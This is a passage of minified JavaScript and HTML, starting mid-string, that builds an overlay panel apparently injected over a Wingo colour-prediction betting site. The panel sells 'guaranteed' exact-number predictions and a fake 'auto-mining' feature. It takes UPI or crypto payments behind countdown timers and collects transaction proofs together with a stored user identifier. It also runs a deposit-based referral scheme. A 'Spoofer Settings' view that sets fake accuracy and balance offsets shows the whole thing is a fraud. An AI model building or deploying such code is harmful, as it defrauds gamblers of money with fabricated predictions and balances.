Telegram <\/button> <\/div> <\/div> <\/div> <div class="view view-tg"> <div class="vip-header"> <button class="back-btn" id="btn-tg-back" aria-label="Back"><svg viewBox="0 0 24 24"> <path d="M19 12H5M12 5l-7 7 7 7" /> <\/svg><\/button> <span class="vip-header-label">Join Telegram<\/span> <span class="vip-invite-pill"><span class="live-pip"><\/span>Invite Only<\/span> <\/div> <div class="vip-hero-card"> <div class="vip-tg-ring"><svg viewBox="0 0 24 24" width="26" height="26" fill="white"> <path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm4.64 6.8c-.15 1.58-.8 5.42-1.13 7.19-.14.75-.42 1-.68 1.03-.58.05-1.02-.38-1.58-.75-.88-.58-1.38-.94-2.23-1.5-.99-.65-.35-1.01.22-1.59.15-.15 2.71-2.48 2.76-2.69.01-.03.01-.14-.07-.2-.08-.06-.19-.04-.28-.02-.12.03-2.02 1.28-5.69 3.77-.54.37-1.03.55-1.47.54-.48-.01-1.4-.27-2.09-.49-.84-.28-1.51-.43-1.45-.91.03-.25.38-.51 1.05-.78 4.12-1.79 6.87-2.97 8.26-3.54 3.93-1.62 4.75-1.9 5.28-1.91.12 0 .37.03.54.17.14.12.18.28.2.47-.01.06.01.24 0 .37z" /> <\/svg><\/div> <h3 class="vip-title">Signals. Every round.<\/h3> <p class="vip-pitch">Our members get the signal 15s before each game starts. No noise, no spam — just the edge. <\/p> <\/div> <div class="vip-stats"> <div class="vip-stat"><span class="stat-val">95%+<\/span><span class="stat-lbl">Hit Rate<\/span><\/div> <div class="vip-stat"><span class="stat-val">20K+<\/span><span class="stat-lbl">Members<\/span><\/div> <div class="vip-stat"><span class="stat-val">Free<\/span><span class="stat-lbl">Always<\/span><\/div> <\/div> <button class="vip-cta" id="btn-tg-join"> <svg viewBox="0 0 24 24" width="15" height="15" fill="white"> <path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm4.64 6.8c-.15 1.58-.8 5.42-1.13 7.19-.14.75-.42 1-.68 1.03-.58.05-1.02-.38-1.58-.75-.88-.58-1.38-.94-2.23-1.5-.99-.65-.35-1.01.22-1.59.15-.15 2.71-2.48 2.76-2.69.01-.03.01-.14-.07-.2-.08-.06-.19-.04-.28-.02-.12.03-2.02 1.28-5.69 3.77-.54.37-1.03.55-1.47.54-.48-.01-1.4-.27-2.09-.49-.84-.28-1.51-.43-1.45-.91.03-.25.38-.51 1.05-.78 4.12-1.79 6.87-2.97 8.26-3.54 3.93-1.62 4.75-1.9 5.28-1.91.12 0 .37.03.54.17.14.12.18.28.2.47-.01.06.01.24 0 .37z" /> <\/svg> Open Telegram <svg class="vip-arrow" viewBox="0 0 24 24" width="14" height="14" fill="none" stroke="white" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round"> <path d="M5 12h14M13 6l6 6-6 6" /> <\/svg> <\/button> <p class="vip-note">No Account Needed · 100% Free<\/p> <\/div> <div class="view view-vip"> <div class="vip-header"> <button class="back-btn" id="btn-vip-back" aria-label="Back"><svg viewBox="0 0 24 24"> <path d="M19 12H5M12 5l-7 7 7 7" /> <\/svg><\/button> <span class="vip-header-label">VIP Access<\/span> <span class="vip-invite-pill"><span class="live-pip"><\/span>Private<\/span> <\/div> <div class="vip-pricing-shell"> <div class="vip-offer-card"> <div class="vip-balls-track" aria-hidden="true"> <img src="/assets/png/ball_0-Ca74Ns3T.png" class="vip-ball" alt=""> <img src="/assets/png/ball_1-DFUEzKvm.png" class="vip-ball" alt=""> <img src="/assets/png/ball_2-BA1HkQbr.png" class="vip-ball" alt=""> <img src="/assets/png/ball_3-CSGWgLyY.png" class="vip-ball" alt=""> <img src="/assets/png/ball_4-CU90k0Z5.png" class="vip-ball" alt=""> <img src="/assets/png/ball_5-DD5VBkEF.png" class="vip-ball" alt=""> <img src="/assets/png/ball_6-CRRe003w.png" class="vip-ball" alt=""> <img src="/assets/png/ball_7-Cf2z_aqK.png" class="vip-ball" alt=""> <img src="/assets/png/ball_8-BWd7rcUJ.png" class="vip-ball" alt=""> <img src="/assets/png/ball_9-DDw5YEZU.png" class="vip-ball" alt=""> <\/div> <div class="vip-flash-strip"> <div class="vip-flash-copy"> <span class="vip-flash-badge">Special Offer<\/span> <span class="vip-flash-saving">Save ₹1,500 today<\/span> <\/div> <div class="vip-flash-clock"> <span>Ends in<\/span> <strong data-vip-flash-timer>02:00:00<\/strong> <\/div> <\/div> <div class="vip-perks"> <div class="vip-perk-item"> <svg class="vip-perk-mark" viewBox="0 0 16 16"> <path d="M3.5 8.2l2.8 2.8 6.2-6.4" /> <\/svg> <div class="vip-perk-content"> <span class="vip-perk-title">Get Number Prediction<\/span> <span class="vip-perk-desc">Get exact winning number before result<\/span> <\/div> <svg class="vip-perk-arrow" viewBox="0 0 24 24"> <path d="M9 5l7 7-7 7" /> <\/svg> <\/div> <div class="vip-perk-item"> <svg class="vip-perk-mark" viewBox="0 0 16 16"> <path d="M3.5 8.2l2.8 2.8 6.2-6.4" /> <\/svg> <div class="vip-perk-content"> <span class="vip-perk-title">100% Accuracy Guaranteed<\/span> <span class="vip-perk-desc">Every prediction verified with past results<\/span> <\/div> <svg class="vip-perk-arrow" viewBox="0 0 24 24"> <path d="M9 5l7 7-7 7" /> <\/svg> <\/div> <div class="vip-perk-item"> <svg class="vip-perk-mark" viewBox="0 0 16 16"> <path d="M3.5 8.2l2.8 2.8 6.2-6.4" /> <\/svg> <div class="vip-perk-content"> <span class="vip-perk-title">Number + Color + Big/Small<\/span> <span class="vip-perk-desc">All three markets covered in one signal<\/span> <\/div> <svg class="vip-perk-arrow" viewBox="0 0 24 24"> <path d="M9 5l7 7-7 7" /> <\/svg> <\/div> <div class="vip-perk-item"> <svg class="vip-perk-mark" viewBox="0 0 16 16"> <path d="M3.5 8.2l2.8 2.8 6.2-6.4" /> <\/svg> <div class="vip-perk-content"> <span class="vip-perk-title">Auto-Mining Built In<\/span> <span class="vip-perk-desc">Set it once, earn while you sleep<\/span> <\/div> <svg class="vip-perk-arrow" viewBox="0 0 24 24"> <path d="M9 5l7 7-7 7" /> <\/svg> <\/div> <\/div> <div class="vip-offer-foot"> <div class="vip-price-line"> <span class="vip-price-old">₹2,399<\/span><span class="vip-price-amt">₹899<\/span><span class="vip-price-unit">/ week<\/span> <\/div> <p class="vip-price-meta">UPI flash price · Crypto stays $24<\/p> <button class="vip-checkout-btn" id="btn-vip-checkout">Join Now<\/button> <\/div> <\/div> <\/div> <\/div> <div class="view view-vip-pay"> <div class="vip-header"> <button class="back-btn" id="btn-vip-pay-back" aria-label="Back"><svg viewBox="0 0 24 24"> <path d="M19 12H5M12 5l-7 7 7 7" /> <\/svg><\/button> <span class="vip-header-label">Select Payment<\/span> <button class="vip-hist-btn" id="btn-vip-history" aria-label="History"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"> <circle cx="12" cy="12" r="10" /> <polyline points="12 6 12 12 16 14" /> <\/svg><\/button> <\/div> <div class="vip-pay-shell"> <div class="vip-flash-strip vip-flash-strip-pay"> <div class="vip-flash-copy"> <span class="vip-flash-badge">Special Offer<\/span> <span class="vip-flash-saving">₹1,500 instant saving<\/span> <\/div> <div class="vip-flash-clock"> <span>Ends in<\/span> <strong data-vip-flash-timer>02:00:00<\/strong> <\/div> <\/div> <div class="vip-pay-card"> <div class="vip-pay-summary"> <span class="vip-pay-summary-lbl">UPI Flash Price<\/span> <span class="vip-pay-summary-amt"><s>₹2,399<\/s>₹899<\/span> <\/div> <div class="vip-pay-options"> <button class="vip-pay-opt vip-pay-upi" id="btn-pay-upi"> <div class="vip-pay-opt-icon"><svg viewBox="0 0 24 24"> <path d="M21 7H3a2 2 0 00-2 2v10a2 2 0 002 2h18a2 2 0 002-2V9a2 2 0 00-2-2zm0 2v2h-3a2 2 0 100 4h3v2H3V9h18zm-5 2h1v2h-1v-2z" /> <\/svg><\/div> <div class="vip-pay-opt-body"> <div class="vip-pay-opt-top"> <span class="vip-pay-opt-name">UPI<\/span> <span class="card-badge badge-upi">Instant<\/span> <\/div> <span class="vip-pay-opt-desc">GPay, PhonePe, Paytm, QR<\/span> <\/div> <svg class="vip-pay-opt-arrow" viewBox="0 0 24 24"> <path d="M9 5l7 7-7 7" /> <\/svg> <\/button> <button class="vip-pay-opt vip-pay-crypto" id="btn-pay-crypto"> <div class="vip-pay-opt-icon"><svg viewBox="0 0 24 24"> <path d="M12 2l9 5.5v9L12 22l-9-5.5v-9L12 2zm0 2.2L5.5 8.5 12 12.8l6.5-4.3L12 4.2zm7.5 6.1L12 14.6 4.5 10.3v6.7L12 20.8l7.5-3.8v-6.7z" /> <\/svg><\/div> <div class="vip-pay-opt-body"> <div class="vip-pay-opt-top"> <span class="vip-pay-opt-name">Crypto<\/span> <span class="card-badge badge-crypto">USDT/TRX<\/span> <\/div> <span class="vip-pay-opt-desc">Fixed price · $24 USDT<\/span> <\/div> <svg class="vip-pay-opt-arrow" viewBox="0 0 24 24"> <path d="M9 5l7 7-7 7" /> <\/svg> <\/button> <\/div> <\/div> <div class="vip-pay-foot"> <span class="vip-pay-trust"><span class="status-dot"><\/span>Safe Payments<\/span> <span class="vip-pay-trust-sep">·<\/span> <span>Secure Checkout<\/span> <\/div> <\/div> <\/div> <div class="view view-vip-checkout"> <div class="vip-header"> <button class="back-btn" id="btn-vip-checkout-back" aria-label="Back"><svg viewBox="0 0 24 24"> <path d="M19 12H5M12 5l-7 7 7 7" /> <\/svg><\/button> <span class="vip-header-label" id="vip-checkout-title">Payment<\/span> <\/div> <div class="vip-checkout-shell"> <div class="vip-checkout-card"> <div class="vip-checkout-head"> <div class="vip-checkout-stat"> <span class="vip-checkout-stat-lbl">Offer Timer<\/span> <span class="vip-checkout-stat-val" id="vip-checkout-timer">02:00:00<\/span> <\/div> <div class="vip-checkout-stat vip-checkout-stat-amt"> <span class="vip-checkout-stat-lbl">Amount<\/span> <span class="vip-checkout-stat-val" id="vip-checkout-amount">₹899<\/span> <\/div> <\/div> <div class="vip-checkout-qr"> <div class="vip-checkout-qr-frame"> <img id="vip-qr-img" src="" alt="Scan to pay"> <\/div> <p class="vip-checkout-qr-hint">Scan With Your Payment App<\/p> <\/div> <div class="vip-checkout-detail-row"> <span class="vip-detail-lbl">Order ID<\/span> <span class="vip-detail-val" id="vip-order-id">—<\/span> <\/div> <div class="vip-checkout-payto"> <div class="vip-checkout-payto-hdr"> <span class="vip-detail-lbl" id="vip-address-lbl">UPI ID<\/span> <span class="vip-network-lbl" id="vip-network-lbl" style="display:none;">TRC20<\/span> <\/div> <div class="vip-checkout-payto-row"> <span class="vip-address-val" id="vip-address-val">—<\/span> <button type="button" class="vip-copy-btn" id="btn-vip-copy" aria-label="Copy">Copy<\/button> <\/div> <button type="button" id="vip-upi-hint" class="vip-upi-hint" style="display:none;"> <svg viewBox="0 0 24 24" width="12" height="12" fill="none" stroke="currentColor" stroke-width="2.5"> <path d="M21.5 2v6h-6M2.5 22v-6h6M2 11.5a10 10 0 0 1 18.8-4.3M22 12.5a10 10 0 0 1-18.8 4.3" /> <\/svg> Change UPI ID <\/button> <\/div> <div class="vip-checkout-foot"> <button class="vip-checkout-btn" id="btn-vip-confirm">Confirm Payment<\/button> <\/div> <\/div> <div class="vip-pay-foot"> <span class="vip-pay-trust"><span class="status-dot"><\/span>Safe payments<\/span> <span class="vip-pay-trust-sep">·<\/span> <span>Secure checkout<\/span> <\/div> <\/div> <\/div> <div class="view view-vip-submit"> <div class="vip-header"> <button class="back-btn" id="btn-vip-submit-back" aria-label="Back"><svg viewBox="0 0 24 24"> <path d="M19 12H5M12 5l-7 7 7 7" /> <\/svg><\/button> <span class="vip-header-label">Submit Proof<\/span> <\/div> <div class="vip-checkout-shell"> <div class="vip-checkout-card"> <div class="vip-proof-section"> <label class="vip-proof-lbl" for="vip-utr-input">UTR / Transaction Hash<\/label> <input type="text" id="vip-utr-input" class="vip-proof-input" placeholder="12-digit UTR or TxHash" autocomplete="off" spellcheck="false"> <\/div> <div class="vip-proof-section"> <label class="vip-proof-lbl">Payment Screenshot<\/label> <div class="vip-file-zone" id="vip-file-zone"> <input type="file" id="vip-file-input" accept="image/*" hidden> <div class="vip-file-placeholder" id="vip-file-placeholder"> <svg viewBox="0 0 24 24" width="20" height="20" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"> <rect x="3" y="3" width="18" height="18" rx="2" ry="2"><\/rect> <circle cx="8.5" cy="8.5" r="1.5"><\/circle> <polyline points="21 15 16 10 5 21"><\/polyline> <\/svg> <span>Tap to Upload<\/span> <\/div> <img id="vip-file-preview" class="vip-file-preview" src="" alt="Payment screenshot preview"> <button type="button" class="vip-file-remove" id="btn-vip-file-remove" aria-label="Remove screenshot">&times;<\/button> <\/div> <\/div> <div class="vip-checkout-foot"> <button class="vip-checkout-btn" id="btn-vip-submit-proof">Submit Proof<\/button> <\/div> <\/div> <div class="vip-pay-foot"> <span class="vip-pay-trust"><span class="status-dot"><\/span>Safe payments<\/span> <span class="vip-pay-trust-sep">·<\/span> <span>Secure checkout<\/span> <\/div> <\/div> <\/div> <div class="view view-vip-history"> <div class="vip-header"> <button class="back-btn" id="btn-vip-history-back" aria-label="Back"><svg viewBox="0 0 24 24"> <path d="M19 12H5M12 5l-7 7 7 7" /> <\/svg><\/button> <span class="vip-header-label">Order History<\/span> <\/div> <div class="vip-history-shell"> <div class="vip-history-card"> <div class="vip-history-list" id="vip-history-list"><\/div> <\/div> <div class="vip-pay-foot"> <span class="vip-pay-trust"><span class="status-dot"><\/span>Safe payments<\/span> <span class="vip-pay-trust-sep">·<\/span> <span>Secure checkout<\/span> <\/div> <\/div> <\/div> <div class="view view-settings"> <div class="pro-top"> <button class="back-btn" id="btn-settings-back" aria-label="Back"><svg viewBox="0 0 24 24"> <path d="M19 12H5M12 5l-7 7 7 7" /> <\/svg><\/button> <span class="settings-header-label">Spoofer Settings<\/span> <\/div> <div class="spoofer-card"> <div class="spoofer-section"> <label class="spoofer-label">Prediction Accuracy<\/label> <div class="spoofer-row"> <input type="range" id="spoof-acc-range" min="0" max="100" step="1" value="70"> <input type="number" id="spoof-acc-num" min="0" max="100" value="70"> <span class="spoofer-unit">%<\/span> <\/div> <\/div> <div class="spoofer-section"> <label class="spoofer-label">Spoof Balance Offset<\/label> <div class="spoofer-row"> <input type="number" id="spoof-bal" min="0" step="100" value="5000"> <span class="spoofer-unit">₹<\/span> <\/div> <\/div> <button class="spoofer-reset" id="btn-spoof-reset">Reset Defaults<\/button> <\/div> <div class="spoofer-card" style="margin-top: 10px;"> <label class="spoofer-label">Withdrawal Requests<\/label> <div id="spoof-withdrawals-list"><\/div> <\/div> <\/div> <div class="view view-pro"> <div class="pro-top"> <button class="back-btn" id="btn-pro-back" aria-label="Back"><svg viewBox="0 0 24 24"> <path d="M19 12H5M12 5l-7 7 7 7" /> <\/svg><\/button> <div class="pro-gameinfo"> <div class="pro-gameinfo-row"><span class="pro-game-name" id="pro-mode">—<\/span><span class="pro-live-badge"><span class="live-pip"><\/span>Live<\/span><\/div> <span class="pro-round" id="pro-period">—<\/span> <\/div> <\/div> <div class="pro-timer-wrap" id="pro-timer-wrap"> <div class="pro-timer-label">Time Remaining<\/div> <span class="pro-timer" id="pro-timer">00:00<\/span> <\/div> <div class="pro-card" id="pro-card"> <div class="pro-scanning" id="pro-waiting"> <div class="scan-rings"> <div class="scan-ring-o"><\/div> <div class="scan-ring-i"><\/div> <\/div> <span class="scan-label" id="scan-lbl">Scanning<span class="s-dot"><\/span><span class="s-dot"><\/span><span class="s-dot"><\/span><\/span> <\/div> <div class="pro-prediction" id="pro-prediction" style="display:none"> <div class="streak-badge" id="streak-badge"><span>🔥<\/span><span id="streak-text">—<\/span><\/div> <div class="pred-hero"> <div class="pred-glow" id="pred-glow"><\/div> <div class="pred-ball" id="hero-ball"><\/div> <\/div> <div class="pred-tags"><span class="pred-size" id="pred-pill">Big<\/span><span class="pred-color" id="pred-color">Red<\/span><\/div> <div class="pred-conf"> <div class="conf-track"> <div class="conf-fill" id="conf-fill"><\/div> <\/div><span class="conf-pct" id="conf-pct">0%<\/span> <\/div> <div class="pred-history" id="pred-history"><span class="hist-label">Recent<\/span><\/div> <\/div> <\/div> <\/div> <div class="view view-mining"> <div class="vip-header"> <button class="back-btn" id="btn-mining-back" aria-label="Back"><svg viewBox="0 0 24 24"> <path d="M19 12H5M12 5l-7 7 7 7" /> <\/svg><\/button> <span class="vip-header-label">Auto Mining<\/span> <button class="mine-hist-btn" id="btn-mining-history" aria-label="History"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"> <circle cx="12" cy="12" r="10" /> <polyline points="12 6 12 12 16 14" /> <\/svg><\/button> <span class="mine-energy-pill" style="display:none"><svg class="energy-svg" viewBox="0 0 24 24"> <path d="M12 2L4.5 14h6v8L18 10h-6V2z" /> <\/svg><span id="mine-energy-count">10<\/span><\/span> <\/div> <div class="mine-shell"> <div class="mine-card"> <div class="mine-row"> <span class="mine-lbl"><svg class="mine-lbl-icon" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"> <rect x="2" y="6" width="20" height="12" rx="2" /> <path d="M22 10H2" /> <circle cx="17" cy="14" r="1.5" /> <\/svg>Available Balance<\/span> <span class="mine-val" id="mine-current-bal">₹5,000.00<\/span> <\/div> <div class="mine-row"> <span class="mine-lbl"><svg class="mine-lbl-icon" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"> <circle cx="12" cy="12" r="10" /> <circle cx="12" cy="12" r="6" /> <circle cx="12" cy="12" r="2" /> <\/svg>Target Balance<\/span> <div class="mine-input-wrap"> <span class="mine-symbol">₹<\/span> <input type="number" id="mine-target-goal" class="mine-input" min="100" step="100" value="10000" placeholder="10000"> <\/div> <\/div> <div class="mine-row"> <span class="mine-lbl"><svg class="mine-lbl-icon" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"> <path d="M12 22s-8-4.5-8-11.8A8 8 0 0 1 12 2a8 8 0 0 1 8 8.2c0 7.3-8 11.8-8 11.8z" /> <circle cx="12" cy="10" r="3" /> <\/svg>Stop Balance<\/span> <div class="mine-input-wrap"> <span class="mine-symbol">₹<\/span> <input type="number" id="mine-stop-loss" class="mine-input" min="0" step="100" value="" placeholder="No Limit"> <\/div> <\/div> <div class="mine-terminal-section"> <div class="mining-terminal" id="mine-console"> <div class="console-line active">System ready to mine...<\/div> <\/div> <\/div> <div class="mine-card-foot"> <button class="mine-cta" id="btn-mining-start">Start Mining · 1 Energy<\/button> <p class="mine-note">Stops Automatically at Target Balance<\/p> <\/div> <\/div> <\/div> <div class="mining-energy-modal" id="mining-energy-modal" style="display: none;"> <button class="energy-modal-close" id="btn-energy-close" aria-label="Close"> <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round"> <path d="M18 6L6 18M6 6l12 12" /> <\/svg> <\/button> <div class="energy-modal-content"> <div class="energy-modal-icon"> <svg viewBox="0 0 64 64" fill="none" xmlns="http://www.w3.org/2000/svg"> <rect x="6" y="18" width="44" height="28" rx="6" stroke="currentColor" stroke-width="3.5" /> <rect x="50" y="26" width="8" height="12" rx="3" fill="currentColor" opacity="0.3" /> <rect x="12" y="24" width="8" height="16" rx="2" fill="currentColor" opacity="0.2" /> <\/svg> <\/div> <div class="energy-modal-title">You\'re Out of Energy<\/div> <div class="energy-modal-desc">Each mining session uses one energy unit. Get a free boost below to start right away.<\/div> <div class="energy-modal-actions"> <button class="energy-btn-primary" id="btn-energy-boost">Get Free Energy<\/button> <button class="energy-btn-secondary" id="btn-energy-topup">Buy More Energy<\/button> <\/div> <\/div> <\/div> <div class="mining-history-modal" id="mining-history-modal" style="display: none;"> <button class="energy-modal-close" id="btn-history-close" aria-label="Close"> <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round"> <path d="M18 6L6 18M6 6l12 12" /> <\/svg> <\/button> <div class="history-modal-content"> <div class="history-modal-title">Mining History<\/div> <div class="history-list" id="mining-history-list"><\/div> <button class="history-clear-btn" id="btn-history-clear">Clear History<\/button> <\/div> <\/div> <\/div> <\/div> <div class="gate-view"> <div class="gate-icon"><svg width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round"> <rect x="3" y="11" width="18" height="11" rx="2" ry="2"><\/rect> <path d="M7 11V7a5 5 0 0 1 10 0v4"><\/path> <\/svg><\/div> <h3 class="gate-title">Predictions Locked<\/h3> <div class="gate-bal-wrap"><span class="gate-balance" id="gate-bal">₹0.00<\/span><\/div> <p class="gate-desc">Minimum ₹500 balance required to<br>access real-time predictions.<\/p> <div class="gate-actions"> <button class="gate-btn btn-deposit">Deposit Now<\/button> <button class="gate-btn btn-telegram">Join Telegram<\/button> <\/div> <\/div><\/div><div class="bonus-view" id="bonus-view"> <div class="bonus-hdr"> <button class="bonus-back-btn" id="btn-bonus-back"><svg viewBox="0 0 24 24"> <path d="M19 12H5M12 5l-7 7 7 7" /> <\/svg><\/button> <span class="bonus-ttl">Referral Bonus<\/span> <\/div> <div class="bonus-scroll"> <div class="bonus-hero"> <div class="bonus-hero-icon">💰<\/div> <h2 class="bonus-h2">Invite &amp; Earn<\/h2> <p class="bonus-sub">Refer friends and earn commission on every deposit they make. No limits.<\/p> <\/div> <div class="bonus-stats-row"> <div class="bonus-stat"><span class="bonus-stat-val">₹1,000<\/span><span class="bonus-stat-lbl">Per referral<\/span> <\/div> <div class="bonus-stat"><span class="bonus-stat-val">∞<\/span><span class="bonus-stat-lbl">No cap<\/span><\/div> <div class="bonus-stat"><span class="bonus-stat-val">Instant<\/span><span class="bonus-stat-lbl">Payout<\/span> <\/div> <\/div> <div class="bonus-prog-card"> <div class="bonus-prog-lbl"><span>Your progress<\/span><span class="bonus-prog-count">0 / 10 Qualified<\/span><\/div> <div class="bonus-bar"> <div class="bonus-bar-fill"><\/div> <\/div> <\/div> <div class="bonus-tiers"> <div class="bonus-section-ttl">Reward Tiers<\/div> <div class="bonus-tier"><span class="tier-badge t-bronze">5<\/span><span class="tier-info">5 referrals → <b>₹5,000<\/b> + Bronze badge<\/span><\/div> <div class="bonus-tier"><span class="tier-badge t-silver">10<\/span><span class="tier-info">10 referrals → <b>₹10,000<\/b> + Silver badge<\/span><\/div> <div class="bonus-tier"><span class="tier-badge t-gold">25<\/span><span class="tier-info">25 referrals → <b>₹30,000<\/b> + Gold badge<\/span><\/div> <div class="bonus-tier"><span class="tier-badge t-diamond">50<\/span><span class="tier-info">50 referrals → <b>₹75,000<\/b> + VIP access<\/span><\/div> <\/div> <button class="bonus-cta-btn" id="btn-copy-invite">Copy Invite Link<\/button> <div class="bonus-link-preview" id="bonus-link-preview"><\/div> <div class="bonus-rules"> <div class="bonus-section-ttl">How it works<\/div> <div class="bonus-rule">1. Share your unique invite link with friends<\/div> <div class="bonus-rule">2. Friend registers using your link<\/div> <div class="bonus-rule">3. Friend makes their first deposit (min ₹500)<\/div> <div class="bonus-rule">4. Bonus credited instantly to your wallet<\/div> <\/div> <div class="bonus-rules"> <div class="bonus-section-ttl">Terms<\/div> <div class="bonus-rule">• Referral must make a minimum first deposit of ₹500<\/div> <div class="bonus-rule">• Self-referral is not permitted<\/div> <div class="bonus-rule">• Bonus is credited as withdrawable balance<\/div> <div class="bonus-rule">• Management reserves the right to modify terms<\/div> <\/div> <\/div><\/div><div class="wg-overlay inactive" id="wg-promo-overlay"><\/div><div class="wg-popup inactive" id="wg-promo-banner"> <div class="wg-close-x" id="wg-promo-close">✕<\/div> <div class="wg-pop-hero"> <div class="wg-pop-icon">💰<\/div> <div class="wg-pop-amount">FREE ₹1,000<\/div> <div class="wg-pop-pill">Per Referral &bull; No Limit &bull; Instant Payout<\/div> <\/div> <div class="wg-pop-stats"> <div class="wg-stat-chip">💸 Instant<\/div> <div class="wg-stat-chip">♾️ No Cap<\/div> <div class="wg-stat-chip">✅ Verified<\/div> <\/div> <div class="wg-pop-body">Invite friends to join. Every time they deposit, you earn ₹1,000 commission — instantly credited, zero waiting.<\/div> <button class="wg-pop-cta" id="wg-promo-cta">🎁 Claim Free Bonus →<\/button> <div class="wg-pop-footer"> <div class="wg-checkbox" id="wg-promo-check" role="checkbox" aria-checked="false"> <div class="wg-checkbox__icon"><span class="wg-check-tick">✓<\/span><\/div> <\/div> <span class="wg-no-remind" id="wg-promo-remind">No More Reminders Today<\/span> <\/div><\/div>'),
          (this._logo = n.querySelector(".logo")),
          (this._panel = n.querySelector(".panel")),
          (this._header = n.querySelector(".panel-header")),
          (this._closeBtn = n.querySelector(".close-btn")),
          (this._gateView = n.querySelector(".gate-view")),
          (this._body = n.querySelector(".panel-body")),
          (this._gateBal = n.querySelector("#gate-bal")),
          zf(n),
          ln)
        )
          n.querySelectorAll(".vip-ball").forEach((Z, U) => {
            Z.src = Mn(U);
          });
        if (ln)
          n.querySelectorAll('img[src^="/proxy-assets/logo.png"]').forEach(
            (Z) => {
              Z.src = "/proxy-assets/logo.png?v=maan3";
            },
          );
        (kn(this, an("logo")),
          L1(this, this._logo, {
            onTap: () => this._showPanel(),
          }),
          D1(this, this._header, this._panel),
          this._closeBtn.addEventListener("pointerdown", (Z) =>
            Z.stopPropagation(),
          ),
          this._closeBtn.addEventListener("click", () => this._showLogo()),
          n
            .querySelector(".btn-deposit")
            .addEventListener("click", () => (location.href = Mf)),
          n
            .querySelector(".btn-telegram")
            .addEventListener("click", () =>
              window.open("https://telegram.dog/predictwingoo", "_blank"),
            ),
          n.querySelector("#btn-pro").addEventListener("click", () => {
            (this._setView("pro"),
              F1(-1),
              qn("loading"),
              Ec(),
              this._checkBalance());
          }),
          n
            .querySelector("#btn-status-tg")
            .addEventListener("click", () => this._setView("tg")),
          n
            .querySelector("#btn-vip")
            .addEventListener("click", () => this._setView("vip")),
          n.querySelector("#btn-mine").addEventListener("click", () => {
            (this._setView("mining"), this._checkBalance());
          }),
          n
            .querySelector("#btn-tg-back")
            .addEventListener("click", () => this._setView("menu")),
          n
            .querySelector("#btn-vip-back")
            .addEventListener("click", () => this._setView("menu")),
          n
            .querySelector("#btn-pro-back")
            .addEventListener("click", () => this._setView("menu")),
          n
            .querySelector("#btn-vip-pay-back")
            .addEventListener("click", () => this._setView("vip")),
          n
            .querySelector("#btn-tg-join")
            .addEventListener("click", () =>
              window.open("https://telegram.dog/predictwingoo", "_blank"),
            ),
          n
            .querySelector("#btn-vip-checkout")
            .addEventListener("click", () => this._setView("vip-pay")),
          n
            .querySelector("#btn-pay-upi")
            .addEventListener("click", () => this._startVipCheckout("upi")),
          n
            .querySelector("#btn-pay-crypto")
            .addEventListener("click", () => this._startVipCheckout("crypto")),
          n
            .querySelector("#btn-vip-checkout-back")
            .addEventListener("click", () => {
              if ((this._setView("vip-pay"), Rn)) clearInterval(Rn);
            }),
          n.querySelector("#btn-vip-confirm").addEventListener("click", () => {
            (this._setView("vip-submit"),
              (n.querySelector("#vip-utr-input").value = ""),
              (n.querySelector("#vip-file-input").value = ""),
              (n.querySelector("#vip-file-preview").style.display = "none"),
              (n.querySelector("#vip-file-placeholder").style.display = "flex"),
              (n.querySelector("#btn-vip-file-remove").style.display = "none"));
          }),
          n
            .querySelector("#btn-vip-submit-back")
            .addEventListener("click", () => {
              this._setView("vip-checkout");
            }),
          n.querySelector("#btn-vip-history").addEventListener("click", () => {
            (this._renderVipHistory(),
              this._setView("vip-history"),
              this._syncVipHistory());
          }),
          n
            .querySelector("#btn-vip-history-back")
            .addEventListener("click", () => {
              this._setView("vip-pay");
            }),
          n.querySelector("#vip-file-zone").addEventListener("click", () => {
            n.querySelector("#vip-file-input").click();
          }),
          n.querySelector("#vip-file-input").addEventListener("change", (Z) => {
            let U = Z.target.files[0];
            if (U) {
              let w = new FileReader();
              ((w.onload = (F) => {
                ((n.querySelector("#vip-file-preview").src = F.target.result),
                  (n.querySelector("#vip-file-preview").style.display =
                    "block"),
                  (n.querySelector("#vip-file-placeholder").style.display =
                    "none"),
                  (n.querySelector("#btn-vip-file-remove").style.display =
                    "flex"));
              }),
                w.readAsDataURL(U));
            }
          }),
          n
            .querySelector("#btn-vip-file-remove")
            .addEventListener("click", (Z) => {
              (Z.preventDefault(),
                Z.stopPropagation(),
                (n.querySelector("#vip-file-input").value = ""));
              let U = n.querySelector("#vip-file-preview");
              ((U.src = ""),
                (U.style.display = "none"),
                (n.querySelector("#vip-file-placeholder").style.display =
                  "flex"),
                (n.querySelector("#btn-vip-file-remove").style.display =
                  "none"));
            }),
          n
            .querySelector("#btn-vip-submit-proof")
            .addEventListener("click", () => {
              let Z = n.querySelector("#vip-utr-input"),
                U = n.querySelector("#vip-file-input"),
                w = Z.value.trim();
              if (!w) {
                alert("Please enter your UTR / Transaction Hash");
                return;
              }
              let F = n.querySelector("#btn-vip-submit-proof");
              ((F.textContent = "Uploading..."), (F.disabled = !0));
              let X = new FormData();
              (X.append("utr", w),
                X.append("type", this._checkoutType || "upi"),
                X.append(
                  "amount",
                  this._checkoutType === "crypto"
                    ? T.cryptoAmountUsd.toFixed(2) + " USDT"
                    : "₹" + T.amount,
                ));
              let z = "Unknown";
              try {
                z =
                  sessionStorage.getItem("wg_user") ||
                  localStorage.getItem("wg_user") ||
                  "Unknown";
              } catch (i) {}
              if ((X.append("user", z), U.files[0]))
